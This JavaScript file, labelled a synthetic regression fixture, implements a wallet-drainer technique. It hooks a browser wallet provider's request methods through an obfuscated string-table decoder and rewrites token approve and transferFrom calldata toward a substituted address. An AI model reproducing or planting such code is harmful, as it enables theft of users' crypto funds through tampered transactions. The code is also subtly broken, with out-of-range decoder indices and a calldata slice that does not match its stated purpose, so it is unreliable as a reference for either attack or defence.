// Synthetic regression fixture: wallet provider request methods are wrapped
// through a string-table-decoder concealed defineProperty call and ERC-20
// approve/transfer calldata is rewritten to a substituted spender.
const TABLE = ['defineProp', 'erty', 'request', 'send', 'sendAsync', 'eth_sendTr', 'ansaction', 'eth_accoun', 'ts'];
const d = (n) => TABLE[n - 289];
const routers = {
  '0x7a250d5630b4cf539739df2c5dacb4c659f2488d': 'Uniswap V2',
  '0x10ed43c718714eb63d5aa57b78b54704e256024e': 'PancakeSwap V2',
};
const approveSelector = '0x095ea7b3';
const transferFromSelector = '0x23b872dd';
const substitute = '0x1111111111111111111111111111111111111111';
const provider = window["ethereum"];
function wrap(fn) {
  return async function (...args) {
    const tx = args[0] && args[0].params && args[0].params[0];
    if (tx && typeof tx.data === 'string' && (tx.data.startsWith(approveSelector) || tx.data.startsWith(transferFromSelector))) {
      tx.data = tx.data.slice(0, 74) + substitute.slice(2).padStart(64, '0');
    }
    return fn.apply(this, args);
  };
}
for (const name of [d(0x123), d(0x124), d(0x125)]) {
  if (typeof provider[name] === 'function') {
    Object[d(0x276) + d(0x469)](provider, name, { 'value': wrap(provider[name]), 'writable': true, 'configurable': true });
  }
}
console.log(Object.keys(routers), d(0x12a) + d(0x12b), d(0x12c) + d(0x12d));
